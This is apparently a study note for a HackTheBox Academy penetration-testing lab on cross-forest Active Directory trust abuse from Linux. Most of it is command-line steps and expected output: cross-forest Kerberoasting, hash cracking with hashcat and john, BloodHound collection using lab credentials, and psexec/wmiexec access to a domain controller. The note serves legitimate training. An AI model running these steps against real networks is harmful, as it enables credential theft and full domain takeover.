---
tags:
  - cpts
  - active-directory
  - cross-forest
  - trust-abuse
  - impacket
  - bloodhound
  - linux
date: "2026-08-14"
status: complete
difficulty: expert
---
---
tags:
  - cpts
  - active-directory
  - cross-forest
  - trust-abuse
  - impacket
  - bloodhound
  - linux
date: "2026-08-14"
status: complete
difficulty: expert
---

# 🐧 Cross-Forest Trust Abuse - from Linux

> [!ABSTRACT] Objective
> Leverage the Impacket toolkit and `bloodhound-python` to exploit forest trust relationships from Linux attack hosts, achieving cross-forest Kerberoasting, foreign group membership discovery, and multi-domain compromise.

> [!INFO] Overview
> **Cross-Forest Trust Abuse from Linux** provides cross-platform capability for cross-forest attacks. This approach enables Linux-based attackers to perform Kerberoasting across trusts, map foreign group memberships, and execute multi-domain compromises using Python-based tools, achieving the exact same technical results as Windows-based native tooling.

---

## 🎫 Cross-Forest Kerberoasting

> [!INFO] Attack Methodology
> - **Tool:** `impacket-GetUserSPNs` with the `-target-domain` flag.
> - **Requirements:** Valid credentials in the source domain, bidirectional trust.
> - **Target:** Service accounts with SPNs in the trusted forest.
> - **Goal:** Obtain TGS tickets for offline cracking.

### Execution Workflow

> [!EXAMPLE] SPN Enumeration
> ```bash
> # Enumerate SPNs in trusted domain
> impacket-GetUserSPNs -target-domain FREIGHTLOGISTICS.LOCAL INLANEFREIGHT.LOCAL/wley
> ```

> [!QUOTE] Expected Output
> ```text
> ServicePrincipalName                 Name      MemberOf                                                PasswordLastSet             LastLogon  Delegation 
> -----------------------------------  --------  ------------------------------------------------------  --------------------------  ---------  ----------
> MSSQLsvc/sql01.freightlogstics:1433  mssqlsvc  CN=Domain Admins,CN=Users,DC=FREIGHTLOGISTICS,DC=LOCAL  2022-03-24 15:47:52.488917  <never>
> ```

> [!EXAMPLE] TGS Ticket Extraction
> ```bash
> # Request TGS tickets for identified SPNs
> impacket-GetUserSPNs -request -target-domain FREIGHTLOGISTICS.LOCAL INLANEFREIGHT.LOCAL/wley
> 
> # Optional: Direct output to file
> impacket-GetUserSPNs -request -target-domain FREIGHTLOGISTICS.LOCAL INLANEFREIGHT.LOCAL/wley -outputfile cross_forest_tgs.txt
> ```

> [!ATTENTION] Extracted Hash Format
> Ensure you capture the full hash string for offline cracking:
> ```text
> $krb5tgs$23$*mssqlsvc$FREIGHTLOGISTICS.LOCAL$FREIGHTLOGISTICS.LOCAL/mssqlsvc*$[hash_data]
> ```

> [!EXAMPLE] Hash Cracking
> ```bash
> # Crack TGS tickets using Hashcat (Mode 13100 = Kerberos 5 TGS-REP etype 23)
> hashcat -m 13100 cross_forest_tgs.txt /usr/share/wordlists/rockyou.txt
> 
> # Alternative with John the Ripper
> john --format=krb5tgs cross_forest_tgs.txt --wordlist=/usr/share/wordlists/rockyou.txt
> ```

---

## 🔍 Foreign Group Membership Discovery

### bloodhound-python Multi-Domain Collection

> [!ATTENTION] DNS Configuration Requirements (CRITICAL GOTCHA)
> `bloodhound-python` strictly requires FQDN resolution to function. You must edit your DNS settings to point to the target domain's DC before running the collector.
> ```bash
> # Edit /etc/resolv.conf for target domain resolution
> sudo nano /etc/resolv.conf
> 
> # Configuration for INLANEFREIGHT.LOCAL:
> #nameserver 1.1.1.1
> #nameserver 8.8.8.8
> domain INLANEFREIGHT.LOCAL
> nameserver 172.16.5.5
> ```

> [!EXAMPLE] Primary Domain Collection
> ```bash
> # Collect BloodHound data from primary domain
> bloodhound-python -d INLANEFREIGHT.LOCAL -dc ACADEMY-EA-DC01 -c All -u forend -p Klmcargo2
> ```

> [!QUOTE] Expected Output
> ```text
> INFO: Found AD domain: inlanefreight.local
> INFO: Found 2 domains in the forest
> INFO: Found 559 computers
> INFO: Found 2950 users
> INFO: Found 183 groups
> INFO: Found 2 trusts
> ```

> [!EXAMPLE] Trusted Domain Collection
> ```bash
> # 1. Update DNS for trusted domain
> sudo nano /etc/resolv.conf
> # Change to:
> domain FREIGHTLOGISTICS.LOCAL
> nameserver 172.16.5.238
> 
> # 2. Collect data from trusted domain (using cross-domain credentials)
> bloodhound-python -d FREIGHTLOGISTICS.LOCAL -dc ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL -c All -u forend@inlanefreight.local -p Klmcargo2
> ```

> [!EXAMPLE] Data Packaging
> ```bash
> # Compress JSON files for BloodHound import
> zip -r cross_forest_bh.zip *.json
> 
> # Import into BloodHound GUI for analysis
> # Use the pre-built "Users with Foreign Domain Group Membership" query
> ```

---

## 🎯 HTB Academy Lab Solutions

> [!INFO] Lab Environment Setup
> ```bash
> # SSH to Linux attack host
> ssh htb-student@10.129.230.129
> # Password: HTB_@cademy_stdnt!
> ```

> [!SUCCESS] Question 1: Cross-Forest Kerberoast Enumeration
> **Question:** "Kerberoast across the forest trust from the Linux attack host. Submit the name of another account with an SPN aside from MSSQLsvc."
> 
> **Solution:**
> ```bash
> # Enumerate all SPNs in trusted domain
> impacket-GetUserSPNs -target-domain FREIGHTLOGISTICS.LOCAL INLANEFREIGHT.LOCAL/wley
> 
> # Look for additional SPN accounts beyond mssqlsvc (e.g., HTTP, CIFS, Exchange)
> ```
> **🎯 Answer:** `[Additional SPN account name from enumeration]` *(Extract from your specific lab output)*

> [!SUCCESS] Question 2: TGS Cracking
> **Question:** "Crack the TGS and submit the cleartext password as your answer."
> 
> **Solution:**
> ```bash
> # Request TGS tickets for all identified SPNs
> impacket-GetUserSPNs -request -target-domain FREIGHTLOGISTICS.LOCAL INLANEFREIGHT.LOCAL/wley -outputfile kerberoast_hashes.txt
> 
> # Crack the extracted hashes
> hashcat -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt
> ```
> **🎯 Answer:** `[Cleartext password from successful hash crack]` *(Extract from Hashcat output)*

> [!SUCCESS] Question 3: Cross-Forest Domain Controller Compromise
> **Question:** "Log in to the ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL Domain Controller using the Domain Admin account password submitted for question #2 and submit the contents of the flag.txt file on the Administrator desktop."
> 
> **Solution:**
> ```bash
> # Use cracked credentials to access target domain controller
> # Method 1: PSExec with obtained credentials
> impacket-psexec FREIGHTLOGISTICS.LOCAL/[cracked_account]:[cracked_password]@ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL
> 
> # Method 2: WMIExec alternative (stealthier)
> impacket-wmiexec FREIGHTLOGISTICS.LOCAL/[cracked_account]:[cracked_password]@ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL
> 
> # Method 3: SMBExec option
> impacket-smbexec FREIGHTLOGISTICS.LOCAL/[cracked_account]:[cracked_password]@ACADEMY-EA-DC03.FREIGHTLOGISTICS.LOCAL
> ```
> 
> **Flag Retrieval (Inside Shell):**
> ```cmd
> C:\Windows\system32> type C:\Users\Administrator\Desktop\flag.txt
> ```
> **🎯 Answer:** `[Contents of flag.txt file]`

---

## ⚠️ Attack Considerations

> [!CAUTION] DNS Configuration Management
> - **Requirement:** `bloodhound-python` and Impacket need strict FQDN resolution.
> - **Solution:** Edit `/etc/resolv.conf` for each target domain sequentially.
> - **Alternative:** Use `/etc/hosts` file entries for specific DC resolution if you don't want to break global DNS.
> - **Restoration:** **Always backup original DNS settings** (`cp /etc/resolv.conf /etc/resolv.conf.bak`) before modification, or your attack box will lose internet access for tool downloads!

> [!ATTENTION] Cross-Domain Authentication Nuances
> - **Credential format:** Use `user@domain.local` (UPN format) for cross-domain auth in Impacket.
> - **Trust direction:** Verify bidirectional trust allows authentication (use `impacket-trust` or BloodHound).
> - **Tool compatibility:** Ensure your Impacket version is up-to-date; older versions struggle with cross-forest TGS requests.
> - **Session management:** Consider authentication session timeouts if the exploit takes a long time to run.

> [!CHECK] Password Reuse Assessment
> - [ ] **Similar accounts:** Check for matching account names across domains (e.g., `administrator`, `svc_backup`).
> - [ ] **Password spraying:** Test cracked passwords against multiple domains using `crackmapexec` / `netexec`.
> - [ ] **Administrative overlap:** Identify shared administrative accounts via BloodHound foreign group mappings.
> - [ ] **Risk documentation:** Document password reuse findings for the final client report (high severity finding).

---

## 🔑 Key Takeaways

> [!INFO] Cross-Platform Forest Attack Capability
> ```text
> Linux Impacket Tools → Cross-Forest Enumeration → Multi-Domain Compromise → Complete Assessment
>    (GetUserSPNs)          (bloodhound-python)         (PSExec/WMIExec)        (Professional Value)
> ```

> [!CHECK] Critical Success Factors
> - **DNS configuration:** Proper name resolution for target domains is the #1 reason Linux AD tools fail.
> - **Tool proficiency:** Impacket suite and `bloodhound-python` mastery.
> - **Multi-domain thinking:** Understanding cross-forest attack implications and trust boundaries.
> - **Credential validation:** Testing obtained credentials across multiple domains to find overlap.

> [!TLDR] Professional Impact
> - **Assessment scope:** Multi-forest security evaluation capability.
> - **Tool flexibility:** Linux-based AD attack proficiency (crucial when dropped into a Linux-only client environment).
> - **Client value:** Comprehensive cross-organizational security assessment.
> - **Risk identification:** Foreign group membership and trust misconfiguration discovery.
> 
> **🐧 Final Thought:** Linux-based Cross-Forest Trust Abuse provides comprehensive multi-domain attack capability - demonstrating that sophisticated forest boundary exploitation can be executed effectively from any platform using powerful Python-based tools!